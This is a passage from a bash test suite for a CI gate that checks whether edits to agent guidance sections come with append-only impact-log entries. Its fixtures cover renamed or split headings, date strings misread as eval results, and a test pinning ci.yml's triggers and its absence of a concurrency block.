- id: beta
  heading: Beta
  file: agents-md/base.md
  status: gap
  bytes: 1

- id: gamma
  heading: Gamma
  file: agents-md/base.md
  status: gap
  bytes: 1
'

    # touch_pre_manifest_fork <dir> <fork base.md> <tip manifest> <head base.md>
    # — the shape every fixture below shares, and the one the deleted
    # approximate pass existed to serve: a branch that forked BEFORE
    # agents-md/eval-coverage.yml existed. The fork commit carries only
    # base.md; main then adds the manifest and docs/guidance-impact.md; the
    # head branch edits base.md and picks up the impact file (so the run
    # reaches manifest resolution rather than B1's separate "impact file
    # missing at head" branch). Echoes "<main sha> <head sha>".
    touch_pre_manifest_fork() {
        local dir="$1"
        rm -rf "$dir"
        mkdir -p "$dir/agents-md/sections"
        git -C "$dir" init -q >/dev/null
        printf '%s' "$2" > "$dir/agents-md/base.md"
        git -C "$dir" -c user.name=test -c user.email=test@localhost add -A
        git -C "$dir" -c user.name=test -c user.email=test@localhost commit -q -m fork-before-manifest
        git -C "$dir" branch -q head-branch

        mkdir -p "$dir/docs"
        printf '%s' "$3" > "$dir/agents-md/eval-coverage.yml"
        printf '%s' "$impact_stub" > "$dir/docs/guidance-impact.md"
        git -C "$dir" -c user.name=test -c user.email=test@localhost add -A
        git -C "$dir" -c user.name=test -c user.email=test@localhost commit -q -m main-adds-manifest-and-impact
        local main_sha
        main_sha=$(git -C "$dir" rev-parse HEAD)

        git -C "$dir" checkout -q head-branch
        printf '%s' "$4" > "$dir/agents-md/base.md"
        mkdir -p "$dir/docs"
        printf '%s' "$impact_stub" > "$dir/docs/guidance-impact.md"
        git -C "$dir" -c user.name=test -c user.email=test@localhost add -A
        git -C "$dir" -c user.name=test -c user.email=test@localhost commit -q -m head-edits-base-md
        printf '%s %s' "$main_sha" "$(git -C "$dir" rev-parse HEAD)"
    }

    # 43c. B1 fixture 1 — a genuine removal beside a rename. Beta is deleted
    #     outright; Gamma is renamed to Gamma2 AND edited. The approximate
    #     pass, walking rows in manifest order, handed Beta's row the only
    #     unclaimed heading left (Gamma2) and then had nothing for Gamma's —
    #     so the gate demanded `beta — edit` and `gamma — remove`: a
    #     RETIREMENT written into the audit trail for a section that was
    #     renamed, not retired. Neither row can be resolved by heading text
    #     at head, so both are named and the run is exit 2.
    local dir43c main43c head43c event43c
    dir43c="$root/fallback_remove_beside_rename"
    read -r main43c head43c <<<"$(touch_pre_manifest_fork "$dir43c" '## Alpha
alpha body

## Beta
beta body

## Gamma
gamma body
' "$abg_manifest" '## Alpha
alpha body

## Gamma2
gamma body CHANGED
')"
    event43c="$TEST_DIR/touch-event-43c.json"
    write_event "$main43c" "$head43c" "$event43c"
    local out43c rc43c=0
    out43c=$(GITHUB_EVENT_PATH="$event43c" node "$script" --repo-root "$dir43c" 2>&1) || rc43c=$?
    if [[ "$rc43c" == 2 ]] && grep -qF -- '"gamma"' <<<"$out43c" && grep -qF -- '"beta"' <<<"$out43c" \
            && grep -qF -- 'could not be matched by heading there' <<<"$out43c" \
            && ! grep -qF -- 'remove' <<<"$out43c"; then
        pass "guidance touch: B1 fixture 1 a real removal beside a rename is exit 2 naming both rows, never a manufactured 'remove' remedy"
    else
        fail "guidance touch: B1 fixture 1 expected exit 2 naming \"beta\" and \"gamma\" with no 'remove' — got exit $rc43c: $(echo "$out43c" | tr '\n' ' ')"
    fi

    # 43d. B1 fixture 2 — a section SPLIT: "## Security" becomes "## Secrets"
    #     (carrying the old body verbatim) plus "## Security and secrets"
    #     (all-new text). The approximate pass resolved `security` to
    #     "Secrets" on edit distance, compared the old body against itself,
    #     found no difference, and exited 0 "nothing to require" — a
    #     wholesale rewrite through the gate with no entry at all. The exact
    #     pass cannot resolve it, so it is exit 2.
    local dir43d main43d head43d event43d
    dir43d="$root/fallback_section_split"
    read -r main43d head43d <<<"$(touch_pre_manifest_fork "$dir43d" '## Security
the original security body
' '- id: security
  heading: Security
  file: agents-md/base.md
  status: gap
  bytes: 1
' '## Secrets
the original security body

## Security and secrets
all new text about secrets, sharing nothing with the old section
')"
    event43d="$TEST_DIR/touch-event-43d.json"
    write_event "$main43d" "$head43d" "$event43d"
    assert_touch "$event43d" "$dir43d" 2 'section "security" could not be matched by heading there' \
        "guidance touch: B1 fixture 2 a section split is exit 2, never exit 0 'nothing to require' on a wholesale rewrite"

    # 43e. B1 fixture 3a — a PURE rename (body byte-identical across it) whose
    #      new heading is FARTHER, by edit distance, than an unrelated heading
    #      that no row claims. "Beta" became "Beta and its friends", but
    #      "Gamma" (16 characters closer) sat unclaimed, so the approximate
    #      pass gave `beta` Gamma's body and reported an edit of a section
    #      nobody touched. A rename needs no entry at all; the false demand
    #      was pure noise. Exit 2 now.
    local dir43e main43e head43e event43e
    dir43e="$root/fallback_rename_nearer_stranger"
    read -r main43e head43e <<<"$(touch_pre_manifest_fork "$dir43e" '## Beta
beta body

## Gamma
gamma body
' '- id: beta
  heading: Beta
  file: agents-md/base.md
  status: gap
  bytes: 1
' '## Beta and its friends
beta body

## Gamma
gamma body
')"
    event43e="$TEST_DIR/touch-event-43e.json"
    write_event "$main43e" "$head43e" "$event43e"
    local out43e rc43e=0
    out43e=$(GITHUB_EVENT_PATH="$event43e" node "$script" --repo-root "$dir43e" 2>&1) || rc43e=$?
    if [[ "$rc43e" == 2 ]] && grep -qF -- 'section "beta" could not be matched by heading there' <<<"$out43e" \
            && ! grep -qF -- 'has no new entry' <<<"$out43e"; then
        pass "guidance touch: B1 fixture 3a a pure rename with a nearer unclaimed heading is exit 2, never a false edit demand"
    else
        fail "guidance touch: B1 fixture 3a expected exit 2 naming \"beta\", with no entry demand — got exit $rc43e: $(echo "$out43e" | tr '\n' ' ')"
    fi

    # 43f. B1 fixture 3b — TWO pure renames, each body byte-identical across
    #      its own rename, that the greedy pass CROSSED: walking rows in
    #      manifest order it gave `beta` the nearest remaining heading
    #      ("Gam") and `gamma` what was left ("Beta and its friends"), so
    #      each row was compared against the OTHER section's body and both
    #      came back as edits. Two false reds, from two renames that need no
    #      entry at all. Exit 2 now, naming both rows.
    local dir43f main43f head43f event43f
    dir43f="$root/fallback_crossed_renames"
    read -r main43f head43f <<<"$(touch_pre_manifest_fork "$dir43f" '## Beta
beta body

## Gamma
gamma body
' '- id: beta
  heading: Beta
  file: agents-md/base.md
  status: gap
  bytes: 1

- id: gamma
  heading: Gamma
  file: agents-md/base.md
  status: gap
  bytes: 1
' '## Beta and its friends
beta body

## Gam
gamma body
')"
    event43f="$TEST_DIR/touch-event-43f.json"
    write_event "$main43f" "$head43f" "$event43f"
    local out43f rc43f=0
    out43f=$(GITHUB_EVENT_PATH="$event43f" node "$script" --repo-root "$dir43f" 2>&1) || rc43f=$?
    if [[ "$rc43f" == 2 ]] && grep -qF -- '"beta"' <<<"$out43f" && grep -qF -- '"gamma"' <<<"$out43f" \
            && grep -qF -- 'could not be matched by heading there' <<<"$out43f" \
            && ! grep -qF -- 'has no new entry' <<<"$out43f"; then
        pass "guidance touch: B1 fixture 3b two pure renames are exit 2 naming both rows, never crossed into two false edit demands"
    else
        fail "guidance touch: B1 fixture 3b expected exit 2 naming \"beta\" and \"gamma\", with no entry demand — got exit $rc43f: $(echo "$out43f" | tr '\n' ' ')"
    fi

    # 43g. B1: the case the EXACT pass is kept for, and the reason deleting
    #     the approximate one costs nothing real — a body edit under an
    #     UNCHANGED heading, on the same pre-manifest fork. The row still
    #     resolves by exact text at head, so the gate still runs and still
    #     demands its "edit" entry. This is the common shape of a
    #     pre-manifest-fork PR; every shape the approximate pass added on top
    #     of it is one of #43a-#43f.
    local dir43g main43g head43g event43g
    dir43g="$root/fallback_exact_still_resolves"
    read -r main43g head43g <<<"$(touch_pre_manifest_fork "$dir43g" "$base_body" "$base_manifest" '## Heading One
CHANGED body by pr

## Heading Two
untouched body
')"
    event43g="$TEST_DIR/touch-event-43g.json"
    write_event "$main43g" "$head43g" "$event43g"
    assert_touch "$event43g" "$dir43g" 1 '"## YYYY-MM-DD — heading-one — edit"' \
        "guidance touch: B1 a body edit under an unchanged heading on a pre-manifest fork still resolves exactly and still requires its edit entry"

    unset -f touch_pre_manifest_fork
    # 44. N6: agents-md/eval-coverage.yml missing at BOTH head and the base
    #     branch's tip (the fallback's own "no usable manifest anywhere"
    #     exit) is a named exit 2, not confused with a mergeable "create the
    #     file" fix — untested until now (test #29 only covers the
    #     fallback-SUCCESS case, where the base tip DOES have a usable copy).
    local dir44="$root/manifest_missing_everywhere"
    rm -rf "$dir44"
    mkdir -p "$dir44/agents-md/sections" "$dir44/docs"
    git -C "$dir44" init -q >/dev/null
    printf '## Heading One\noriginal body\n' > "$dir44/agents-md/base.md"
    git -C "$dir44" -c user.name=test -c user.email=test@localhost add -A
    git -C "$dir44" -c user.name=test -c user.email=test@localhost commit -q -m base-no-manifest-anywhere
    local base44
    base44=$(git -C "$dir44" rev-parse HEAD)

    printf '## Heading One\nCHANGED body\n' > "$dir44/agents-md/base.md"
    git -C "$dir44" -c user.name=test -c user.email=test@localhost add -A
    git -C "$dir44" -c user.name=test -c user.email=test@localhost commit -q -m head-still-no-manifest
    local head44
    head44=$(git -C "$dir44" rev-parse HEAD)

    local event44="$TEST_DIR/touch-event-44.json"
    write_event "$base44" "$head44" "$event44"
    assert_touch "$event44" "$dir44" 2 'does not exist at' \
        "guidance touch: N6 the manifest missing at BOTH head and the base branch's tip is a named exit 2, not confused with a fixable merge/rebase case"

    # 45. N7: RESULT_PATTERN's fraction alternative used to match a
    #     slash-delimited DATE fragment ("2026/09" inside "2026/09/05") as if
    #     it were a score fraction — "Eval: TBD as of 2026/09/05" cites no
    #     measurement at all.
    local dir45="$root/date_shaped_not_a_result" base45 head45 event45
    base45=$(touch_repo_init date_shaped_not_a_result "$base_body" "$base_manifest")
    head45=$(touch_commit "$dir45" edit '## Heading One
CHANGED body

## Heading Two
untouched body
' "$base_manifest" '
---

## 2026-09-04 — heading-one — edit
- Eval: TBD as of 2026/09/05
')
    event45="$TEST_DIR/touch-event-45.json"
    write_event "$base45" "$head45" "$event45"
    assert_touch "$event45" "$dir45" 1 'is insufficient' \
        "guidance touch: N7 a slash-delimited date fragment ('2026/09' inside '2026/09/05') is not mistaken for a score fraction"

    # 46. N7: RESULT_PATTERN's exit-code alternative required "exit" directly
    #     followed by a digit, so the common phrasing "exit code 0" (with
    #     "code" in between) was rejected as an unrecognized Eval: line even
    #     though it names a real, specific result.
    local dir46="$root/exit_code_phrasing" base46 head46 event46
    base46=$(touch_repo_init exit_code_phrasing "$base_body" "$base_manifest")
    head46=$(touch_commit "$dir46" edit '## Heading One
CHANGED body

## Heading Two
untouched body
' "$base_manifest" '
---

## 2026-09-04 — heading-one — edit
- Eval: exit code 0, evals/guidance/foo/
')
    event46="$TEST_DIR/touch-event-46.json"
    write_event "$base46" "$head46" "$event46"
    assert_touch "$event46" "$dir46" 0 'all have a sufficient' \
        "guidance touch: N7 'exit code 0' is recognized as a real result, not rejected for lacking a bare 'exit N'"

    # 47. S1: parseImpactEntries truncated an entry's body at the FIRST `---`
    #     in its range, while its own comment described a TRAILING one. An
    #     entry with a thematic break INSIDE it therefore had everything
    #     after that break exempted from the append-only compare: heading-two's
    #     "- Outcome:" line, written below an intra-entry `---`, is rewritten
    #     in place here beside a real, correctly-documented touch of
    #     heading-one — and the run came back exit 0. Truncation now happens
    #     only at an hr that is the LAST non-blank content before the next
    #     heading (a separator between entries), so an intra-entry break
    #     truncates nothing.
    local dir47="$root/intra_entry_thematic_break"
    rm -rf "$dir47"
    mkdir -p "$dir47/agents-md/sections" "$dir47/docs"
    git -C "$dir47" init -q >/dev/null
    printf '%s' "$base_body" > "$dir47/agents-md/base.md"
    printf '%s' "$base_manifest" > "$dir47/agents-md/eval-coverage.yml"
    printf '%s%s' "$impact_stub" '
---

## 2026-09-04 — heading-two — edit
- Motivation: the original motivation
- Change: the original change
- Eval: exit 0, n=3

---

- Outcome: merged 2026-09-04
' > "$dir47/docs/guidance-impact.md"
    git -C "$dir47" -c user.name=test -c user.email=test@localhost add -A
    git -C "$dir47" -c user.name=test -c user.email=test@localhost commit -q -m base
    local base47
    base47=$(git -C "$dir47" rev-parse HEAD)

    printf '%s' '## Heading One
CHANGED body

## Heading Two
untouched body
' > "$dir47/agents-md/base.md"
    printf '%s%s' "$impact_stub" '
---

## 2026-09-05 — heading-one — edit
- Motivation: the real touch
- Change: the real change
- Eval: exit 0, n=5
- Outcome: merged 2026-09-05

## 2026-09-04 — heading-two — edit
- Motivation: the original motivation
- Change: the original change
- Eval: exit 0, n=3

---

- Outcome: REWRITTEN below the thematic break
' > "$dir47/docs/guidance-impact.md"
    git -C "$dir47" -c user.name=test -c user.email=test@localhost add -A
    git -C "$dir47" -c user.name=test -c user.email=test@localhost commit -q -m real-touch-plus-reword-below-an-hr
    local head47
    head47=$(git -C "$dir47" rev-parse HEAD)

    local event47="$TEST_DIR/touch-event-47.json"
    write_event "$base47" "$head47" "$event47"
    assert_touch "$event47" "$dir47" 1 'was changed in place' \
        "guidance touch: S1 a reword below an intra-entry thematic break is still an append-only violation"

    # 48a. S1, the other direction — the property the hr truncation exists to
    #      hold, which the fix must not break: an entry's identity must not
    #      depend on whether a `---` separates it from its neighbor. Nothing
    #      in agents-md changes here; the only edit is REMOVING the separator
    #      between two existing entries. Both entries must still be found
    #      byte-for-byte at head, so the run is exit 0.
    local dir48a="$root/separator_removed" base48a head48a event48a
    rm -rf "$dir48a"
    mkdir -p "$dir48a/agents-md/sections" "$dir48a/docs"
    git -C "$dir48a" init -q >/dev/null
    printf '%s' "$base_body" > "$dir48a/agents-md/base.md"
    printf '%s' "$base_manifest" > "$dir48a/agents-md/eval-coverage.yml"
    printf '%s%s' "$impact_stub" '
---

## 2026-09-05 — heading-one — edit
- Eval: exit 0, n=5

---

## 2026-09-04 — heading-two — edit
- Eval: exit 0, n=3
' > "$dir48a/docs/guidance-impact.md"
    git -C "$dir48a" -c user.name=test -c user.email=test@localhost add -A
    git -C "$dir48a" -c user.name=test -c user.email=test@localhost commit -q -m base
    base48a=$(git -C "$dir48a" rev-parse HEAD)

    printf '%s%s' "$impact_stub" '
---

## 2026-09-05 — heading-one — edit
- Eval: exit 0, n=5

## 2026-09-04 — heading-two — edit
- Eval: exit 0, n=3
' > "$dir48a/docs/guidance-impact.md"
    git -C "$dir48a" -c user.name=test -c user.email=test@localhost add -A
    git -C "$dir48a" -c user.name=test -c user.email=test@localhost commit -q -m drop-the-separator
    head48a=$(git -C "$dir48a" rev-parse HEAD)

    event48a="$TEST_DIR/touch-event-48a.json"
    write_event "$base48a" "$head48a" "$event48a"
    assert_touch "$event48a" "$dir48a" 0 'nothing to require' \
        "guidance touch: S1 removing a --- separator between two entries changes neither entry's identity"

    # 48b. The same normalisation in the other direction: ADDING a separator
    #      between two entries that had none.
    local dir48b="$root/separator_added" base48b head48b event48b
    rm -rf "$dir48b"
    mkdir -p "$dir48b/agents-md/sections" "$dir48b/docs"
    git -C "$dir48b" init -q >/dev/null
    printf '%s' "$base_body" > "$dir48b/agents-md/base.md"
    printf '%s' "$base_manifest" > "$dir48b/agents-md/eval-coverage.yml"
    printf '%s%s' "$impact_stub" '
---

## 2026-09-05 — heading-one — edit
- Eval: exit 0, n=5

## 2026-09-04 — heading-two — edit
- Eval: exit 0, n=3
' > "$dir48b/docs/guidance-impact.md"
    git -C "$dir48b" -c user.name=test -c user.email=test@localhost add -A
    git -C "$dir48b" -c user.name=test -c user.email=test@localhost commit -q -m base
    base48b=$(git -C "$dir48b" rev-parse HEAD)

    printf '%s%s' "$impact_stub" '
---

## 2026-09-05 — heading-one — edit
- Eval: exit 0, n=5

---

## 2026-09-04 — heading-two — edit
- Eval: exit 0, n=3
' > "$dir48b/docs/guidance-impact.md"
    git -C "$dir48b" -c user.name=test -c user.email=test@localhost add -A
    git -C "$dir48b" -c user.name=test -c user.email=test@localhost commit -q -m add-a-separator
    head48b=$(git -C "$dir48b" rev-parse HEAD)

    event48b="$TEST_DIR/touch-event-48b.json"
    write_event "$base48b" "$head48b" "$event48b"
    assert_touch "$event48b" "$dir48b" 0 'nothing to require' \
        "guidance touch: S1 adding a --- separator between two entries changes neither entry's identity"

    # 49. S2/N7: the file's own header block, read as prose. Three claims in
    #     it had drifted from the code it describes — it named a
    #     `checkAppendOnly` that does not exist (the function is
    #     `appendOnlyViolation`), described the "trailing suffix" comparison
    #     S4 replaced with multiset membership, and said the check catches a
    #     reworded `Eval:` line where S3 widened it to the entry's full body.
    #     A header that describes a different program than the one below it
    #     is worse than no header: it is read and believed. Pinned the same
    #     way the other self-consistency tests in this suite pin a claim —
    #     `grep -F` for the tokens, and the wrap-proof prose assertions for
    #     the sentences.
    local touch_header="$TEST_DIR/touch-header-block.txt"
    sed -n '2,/^ \*\//p' "$script" | sed -e 's|^ \* \{0,1\}||' -e 's|^ \*/$||' > "$touch_header"
    if [[ -s "$touch_header" ]] && grep -qF -- "APPEND-ONLY IS ENFORCED TWO WAYS" "$touch_header"; then
        pass "guidance touch: S2 the header block is extractable, so the assertions below are not vacuous"
    else
        fail "guidance touch: S2 could not extract the header block from $script — every assertion below would be vacuous"
    fi
    assert_contains "$touch_header" "appendOnlyViolation" \
        "guidance touch: S2 the header names appendOnlyViolation, the function that actually exists"
    assert_not_contains "$touch_header" "checkAppendOnly" \
        "guidance touch: S2 the header no longer names a checkAppendOnly that was never in this file"
    assert_not_contains "$touch_header" "trailing suffix" \
        "guidance touch: S2 the header no longer describes the trailing-suffix compare S4 replaced"
    assert_prose_contains "$touch_header" "not just its Eval: line" \
        "guidance touch: S2 the header says the append-only compare covers the entry's full body, as S3 made it"
    assert_prose_contains "$touch_header" "by multiset membership rather than at any fixed position" \
        "guidance touch: S2 the header says the compare is positionless, as S4 made it"

    # N7/N2: the two things this gate deliberately does NOT check. Both are
    # live questions a reader arrives with — "why did my out-of-order entry
    # pass?" and "why did this obviously bogus date pass?" — and the answer
    # to each is a decision, not an oversight, so the header has to say so.
    assert_contains "$touch_header" "WHAT THIS GATE DOES NOT CHECK" \
        "guidance touch: N7 the header carries an explicit list of what the gate does not check"
    assert_prose_contains "$touch_header" "Ordering is a convention here, not a gate" \
        "guidance touch: N2 the header records that entry order is unenforced by design"
    assert_prose_contains "$touch_header" "A GARBAGE DATE ON AN ENTRY NO TOUCH NEEDED" \
        "guidance touch: N7 the header records the garbage-dated entry with no touch as a known, accepted gap"

    # N2: and the doc the header defers to has to agree. "newest first" reads
    # as a rule the gate enforces unless the doc says otherwise — it is a
    # reader's convention, and S4 deliberately stopped checking position.
    assert_prose_contains "$REPO_ROOT/docs/guidance-impact.md" \
        "a convention for readers, not a rule the gate checks" \
        "guidance touch: N2 docs/guidance-impact.md says newest-first is a convention, not something the gate checks"

    # N4: README's own statement of the two conditional Eval: forms had
    # nothing holding it to the code. classifyEval/evalLegalForStatus are
    # tested directly (tests #2, #3, #23, #25 above), but the README sentence
    # a reader actually reaches for was free to drift away from them — and a
    # gate's documented rule drifting is how someone writes an entry that CI
    # then rejects for a reason the docs said was fine. Wrap-proof, because
    # the sentence spans a line break in the file.
    assert_prose_contains "$REPO_ROOT/README.md" \
        "\`exempt (skipped row)\` (legal only while the row is \`skipped\`)" \
        "guidance touch: N4 README pins exempt (skipped row) to a skipped row"
    assert_prose_contains "$REPO_ROOT/README.md" \
        "\`none — no fixture yet\` (legal only while the row is \`gap\`)" \
        "guidance touch: N4 README pins none — no fixture yet to a gap row"

    # 50. N3: RESULT_PATTERN's fraction alternative guarded against a
    #     3-segment slash date with a lookbehind and a lookahead, which is a
    #     rule about a number's NEIGHBORS and so reads three other date
    #     shapes as measurements: "2026/09" (two segments — nothing on either
    #     side to trip the guards), "09/05/2026" (US order — the "05/2026"
    #     window is preceded by only two digits, so the 4-digit lookbehind
    #     never fires), and "2026/09/05/06" (the "05/06" window, same reason).
    #     None of the three cites a result. The date shapes are now removed
    #     from the line before the result pattern is applied at all, which is
    #     a rule about the DATE rather than about a fraction's neighbors.
    #
    #     Six cases, run through one helper: the three shapes above must be
    #     insufficient, and the three result forms the entry format documents
    #     must still be accepted. ("exit code 0", the fourth accepted form,
    #     is test #46 above.)
    assert_eval_line() {
        local name="$1" eval_text="$2" want_exit="$3" want_substr="$4" label="$5"
        local dir="$root/$name" base head event
        base=$(touch_repo_init "$name" "$base_body" "$base_manifest")
        head=$(touch_commit "$dir" edit '## Heading One
CHANGED body

## Heading Two
untouched body
' "$base_manifest" "
---

## 2026-09-04 — heading-one — edit
- Eval: $eval_text
")
        event="$TEST_DIR/touch-event-$name.json"
        write_event "$base" "$head" "$event"
        assert_touch "$event" "$dir" "$want_exit" "$want_substr" "$label"
    }

    assert_eval_line n3_two_segment_date 'TBD as of 2026/09' 1 'is insufficient' \
        "guidance touch: N3 a two-segment year-led date ('2026/09') is not mistaken for a score fraction"
    assert_eval_line n3_us_order_date 'TBD as of 09/05/2026' 1 'is insufficient' \
        "guidance touch: N3 a US-order date ('09/05/2026') is not mistaken for a score fraction"
    assert_eval_line n3_four_segment_date 'ratio 2026/09/05/06' 1 'is insufficient' \
        "guidance touch: N3 a four-segment date-shaped string ('2026/09/05/06') is not mistaken for a score fraction"
    assert_eval_line n3_exit_code 'exit 0, evals/guidance/foo/' 0 'all have a sufficient' \
        "guidance touch: N3 a bare exit code ('exit 0') is still a real result"
    assert_eval_line n3_fraction 'section 7.0/8 vs none 4.3/8, evals/guidance/foo/' 0 'all have a sufficient' \
        "guidance touch: N3 a score fraction ('7.0/8') is still a real result"
    assert_eval_line n3_sample_size 'n=3, evals/guidance/foo/' 0 'all have a sufficient' \
        "guidance touch: N3 a sample size ('n=3') is still a real result"

    # A date sitting BESIDE a real result is the case the strip must not
    # break: "exit 0 (2026-09-05)" loses only the date.
    assert_eval_line n3_result_with_a_date 'exit 0 (2026-09-05), evals/guidance/foo/' 0 'all have a sufficient' \
        "guidance touch: N3 stripping the date leaves a real result beside it intact"

    unset -f assert_eval_line

    # 51. N5: gitMergeBase's catch fell back to `e.message` when git wrote
    #     nothing to stderr, and execFileSync's own message is "Command
    #     failed: git merge-base <a> <b>" — so the reported error repeated
    #     the command this script had already named and said nothing else:
    #     "git merge-base A B failed: Command failed: git merge-base A B".
    #     The case that produces it is real and silent: two VALID shas with
    #     no common ancestor (an orphan branch) exit 1 with an empty stderr
    #     and an empty stdout. A short fixed phrase now covers that, and
    #     git's own stderr is still quoted whenever there is any.
    local dir51="$root/orphan_no_common_ancestor"
    rm -rf "$dir51"
    mkdir -p "$dir51/agents-md/sections" "$dir51/docs"
    git -C "$dir51" init -q >/dev/null
    printf '%s' "$base_body" > "$dir51/agents-md/base.md"
    printf '%s' "$base_manifest" > "$dir51/agents-md/eval-coverage.yml"
    printf '%s' "$impact_stub" > "$dir51/docs/guidance-impact.md"
    git -C "$dir51" -c user.name=test -c user.email=test@localhost add -A
    git -C "$dir51" -c user.name=test -c user.email=test@localhost commit -q -m first-root
    local base51
    base51=$(git -C "$dir51" rev-parse HEAD)

    git -C "$dir51" checkout -q --orphan second-root
    git -C "$dir51" rm -rq --cached .
    printf '%s' "$base_body" > "$dir51/agents-md/base.md"
    printf '%s' "$base_manifest" > "$dir51/agents-md/eval-coverage.yml"
    printf '%s' "$impact_stub" > "$dir51/docs/guidance-impact.md"
    git -C "$dir51" -c user.name=test -c user.email=test@localhost add -A
    git -C "$dir51" -c user.name=test -c user.email=test@localhost commit -q -m second-root
    local head51
    head51=$(git -C "$dir51" rev-parse HEAD)

    local event51="$TEST_DIR/touch-event-51.json"
    write_event "$base51" "$head51" "$event51"
    local out51 rc51=0
    out51=$(GITHUB_EVENT_PATH="$event51" node "$script" --repo-root "$dir51" 2>&1) || rc51=$?
    if [[ "$rc51" == 2 ]] && grep -qF -- "git merge-base $base51 $head51 failed:" <<<"$out51" \
            && grep -qF -- "git printed no error" <<<"$out51" \
            && ! grep -qF -- "Command failed" <<<"$out51"; then
        pass "guidance touch: N5 two valid shas with no common ancestor name the failure once, never doubled by execFileSync's own message"
    else
        fail "guidance touch: N5 expected exit 2 naming the command once plus a fixed phrase, with no 'Command failed' — got exit $rc51: $(echo "$out51" | tr '\n' ' ')"
    fi

    unset -f touch_repo_init
    unset -f touch_commit
    unset -f write_event
    unset -f assert_touch
}

# ── Test 7g: ci.yml's trigger set, and the absence that makes it safe ─────
#
# THE CLAIM THIS PINS. ci.yml carries a `workflow_dispatch` trigger and a long
# comment arguing the addition is safe. That argument rests on two properties,
# and only one of them lives in another repo: its `test` context is meant to
# be required per cms-platform#437, which is exactly why the local
# no-concurrency half is load-bearing; that this file has NO `concurrency:`
# block, at workflow or job level, is local and is the half a future tidy-up
# adds without reading why it was missing. With both a dispatch and a
# concurrency group, two events on one head sha can leave a cancelled run
# behind — the trap in AGENTS.md.
#
# Locked here because this repo's own convention says so and the precedent sits
# a few hundred lines up: test_bump_workflow asserts skills-lock-bump.yml's
# concurrency.group, its cancel-in-progress AND fails if a pull_request trigger
# ever appears — the mirror image of this file's requirement, since that
# workflow is safe to cancel precisely because no PR event can give it a
# context. Until this test, nothing in the suite read ci.yml at all: the file
# that decides whether every other assertion here even runs was the one file
# with no assertion on it.
#
# The trigger set is asserted EXACTLY rather than "contains workflow_dispatch".
# The comment declares three; a fourth arriving unread — `schedule`,
# `pull_request_target`, a `push` widened past `main` — changes which events
# can collide on a sha, and that collision is the entire subject of the
# argument the comment makes.
#
# SINCE THE SHARD SPLIT the `test` job is only an aggregator: the integration
# suite runs in the `suite` matrix and every other gate in `checks`, so the
# step-level assertions below that used to read the `test` job now read
# `checks`, and the aggregator's own shape — the part that decides whether a
# red shard can still reach a green required context — is asserted here too.
test_ci_workflow_shape() {
    echo ""
    echo "=== Test: ci.yml's triggers, and the concurrency block it must not have ==="

    local wf="$REPO_ROOT/.github/workflows/ci.yml"
    local shape="$TEST_DIR/ci-workflow-shape.txt"
    local err="$TEST_DIR/ci-workflow-shape.err"

    if ! workflow_shape "$wf" > "$shape" 2> "$err"; then
        fail "ci workflow: could not parse $wf — $(head -1 "$err")"
        return
    fi

    # VACUITY GUARD, and not a formality here: both assertions below are about
    # what a set does or does not contain, and the empty set satisfies "no
    # concurrency anywhere" perfectly. A parse that silently yielded nothing —
    # a `jobs:` key that moved, an `on:` this helper could not read — would
    # hand back a clean bill of health for a file it never looked at, which is
    # the exact failure the rest of this change set exists to close.
    local triggers jobs
    triggers=$(awk '$1 == "trigger" { print $2 }' "$shape" | sort | tr '\n' ' ' | sed 's/ $//')
    jobs=$(awk '$1 == "job" { print $2 }' "$shape" | sort | tr '\n' ' ' | sed 's/ $//')
    if [[ -n "$triggers" && -n "$jobs" ]]; then
        pass "ci workflow: parses, and declares at least one trigger and at least one job"
    else
        fail "ci workflow: parses, and declares at least one trigger and at least one job — got triggers '${triggers:-none}' and jobs '${jobs:-none}', so every assertion below would be vacuous"
        return
    fi

    # The job set is exact too: `test` is the one required context and only
    # an aggregator, so a job added beside `suite` and `checks` that `test`
    # does not need is a job whose failure nothing required ever sees.
    if [[ "$jobs" == "checks suite test" ]]; then
        pass "ci workflow: its jobs are exactly suite, checks and the test aggregator"
    else
        fail "ci workflow: its jobs should be exactly 'checks suite test', got '$jobs' — a new job must also be a need of the required test aggregator, or its failure never blocks a merge"
    fi

    if [[ "$triggers" == "pull_request push workflow_dispatch" ]]; then
        pass "ci workflow: its triggers are exactly push, pull_request and workflow_dispatch"
    else
        fail "ci workflow: its triggers should be exactly 'pull_request push workflow_dispatch', got '$triggers' — the comment above workflow_dispatch argues from WHICH events can produce a run for one head sha, so re-read it before adding or removing one"
    fi

    # The push filter is exactly [main]: parsed by the same YAML reader as
    # the trigger set, never a regex over the file. A negative case on a
    # scratch copy with `"**"` proves the assertion can fail.
    local push_branches
    push_branches=$(awk '$1 == "push_branches" { print $2 }' "$shape")
    if [[ "$push_branches" == "main" ]]; then
        pass "ci workflow: on.push.branches is exactly [main]"
    else
        fail "ci workflow: on.push.branches should be exactly [main], got '${push_branches:-none}' — a wider filter runs the whole workflow twice per PR branch push (push and pull_request on one head sha) against the concurrent-job cap"
    fi
    local wide_wf="$TEST_DIR/ci-wide-push.yml"
    local wide_shape="$TEST_DIR/ci-wide-push-shape.txt"
    if sed 's/^    branches: \[main\]$/    branches: ["**"]/' "$wf" > "$wide_wf" \
            && ! cmp -s "$wf" "$wide_wf" \
            && workflow_shape "$wide_wf" > "$wide_shape" 2>/dev/null \
            && [[ "$(awk '$1 == "push_branches" { print $2 }' "$wide_shape")" == "**" ]]; then
        pass "ci workflow: a scratch copy with push branches [\"**\"] reads back as ** (the [main] assertion would fail on it)"
    else
        fail "ci workflow: could not build or read the scratch copy with push branches [\"**\"], so the [main] assertion is unproven"
    fi

    local found
    found=$(awk '$1 == "concurrency" { print $2 }' "$shape" | sort | tr '\n' ' ' | sed 's/ $//')
    if [[ -z "$found" ]]; then
        pass "ci workflow: no concurrency group, at workflow or job level"
    else
        fail "ci workflow: it now has a concurrency group ($found) — with workflow_dispatch on the same file, two events on one head sha can leave a cancelled run behind. Read the comment above the trigger, and AGENTS.md on required checks, before keeping both"
    fi

    # S3: nothing pinned the Guidance touch gate's own wiring — deleting the
    # whole step, or its `if:`, or reordering it ahead of the manifest
    # coverage step it depends on running first, left the suite green.

    local touch_facts="$TEST_DIR/ci-workflow-touch-facts.txt"
    local touch_err="$TEST_DIR/ci-workflow-touch-facts.err"
    if workflow_step_by_run "$wf" "check-guidance-touch.js" checks > "$touch_facts" 2> "$touch_err"; then
        if grep -qxF -- "found" "$touch_facts" \
                && grep -qxF -- "if github.event_name == 'pull_request'" "$touch_facts"; then
            pass "ci workflow: the Guidance touch gate step runs scripts/check-guidance-touch.js only on pull_request"
        else
